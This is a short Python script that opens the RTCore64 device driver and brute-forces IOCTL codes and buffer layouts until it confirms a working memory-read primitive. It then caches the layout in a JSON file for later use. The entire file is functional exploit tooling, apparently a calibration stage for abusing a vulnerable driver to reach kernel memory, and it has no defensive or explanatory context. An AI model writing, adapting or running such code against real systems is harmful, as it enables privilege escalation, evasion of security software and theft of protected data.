# rtcheck.py - confirms the loaded driver really reads, and caches the working layout
import ctypes, ctypes.wintypes as wt, struct, json, os, sys

k32 = ctypes.WinDLL("kernel32", use_last_error=True)
k32.DeviceIoControl.restype = wt.BOOL
k32.DeviceIoControl.argtypes = [wt.HANDLE, wt.DWORD, ctypes.c_void_p, wt.DWORD,
                                ctypes.c_void_p, wt.DWORD, ctypes.POINTER(wt.DWORD), ctypes.c_void_p]
k32.CreateFileW.restype = ctypes.c_void_p
k32.VirtualAlloc.restype = ctypes.c_void_p
k32.VirtualAlloc.argtypes = [ctypes.c_void_p, ctypes.c_size_t, wt.DWORD, wt.DWORD]

CAL = os.path.join(os.path.dirname(os.path.abspath(__file__)), "robrun_rtcore.json")

h = k32.CreateFileW("\\\\.\\RTCore64", 0xC0000000, 0, None, 3, 0, None)
if h in (0, -1, None):
    print("NO_DEVICE")
    sys.exit(1)

s = k32.VirtualAlloc(ctypes.c_void_p(0x20000000), 0x1000, 0x3000, 0x04) \
    or k32.VirtualAlloc(None, 0x1000, 0x3000, 0x04)
if not s:
    print("NO_SCRATCH")
    sys.exit(1)

pat = b"MZ" + bytes((i * 7 + 3) & 0xFF for i in range(0xFFE))
ctypes.memmove(s, pat, 0x1000)

layouts = [(0x80002048, 8, 0x10, 0x30), (0x80002048, 0, 8, 0x30),
           (0x80002048, 8, 0x18, 0x30), (0x80002048, 0, 0x10, 0x30),
           (0x8000204C, 8, 0x10, 0x30), (0x80002048, 0, 8, 0x18)]

for ioctl, aoff, soff, insz in layouts:
    for size in (8, 4):
        try:
            ib = ctypes.create_string_buffer(max(insz, soff + 8))
            struct.pack_into("<Q", ib, aoff, s)
            struct.pack_into("<I", ib, soff, size)
            ob = ctypes.create_string_buffer(0x80)
            got = wt.DWORD(0)
            if not k32.DeviceIoControl(h, ioctl, ib, insz, ob, 0x80, ctypes.byref(got), None):
                continue
            pos = ob.raw.find(b"MZ")
            if pos < 0 or ob.raw[pos:pos + size] != pat[:size]:
                continue
            json.dump({"ioctl": ioctl, "aoff": aoff, "soff": soff, "insz": insz,
                       "outsz": 0x80, "voff": pos, "bulk": size}, open(CAL, "w"))
            print("READ_OK ioctl=0x%08X addr@%d size@%d voff=0x%X bulk=%d"
                  % (ioctl, aoff, soff, pos, size))
            sys.exit(0)
        except Exception:
            continue

print("READ_FAIL")
sys.exit(1)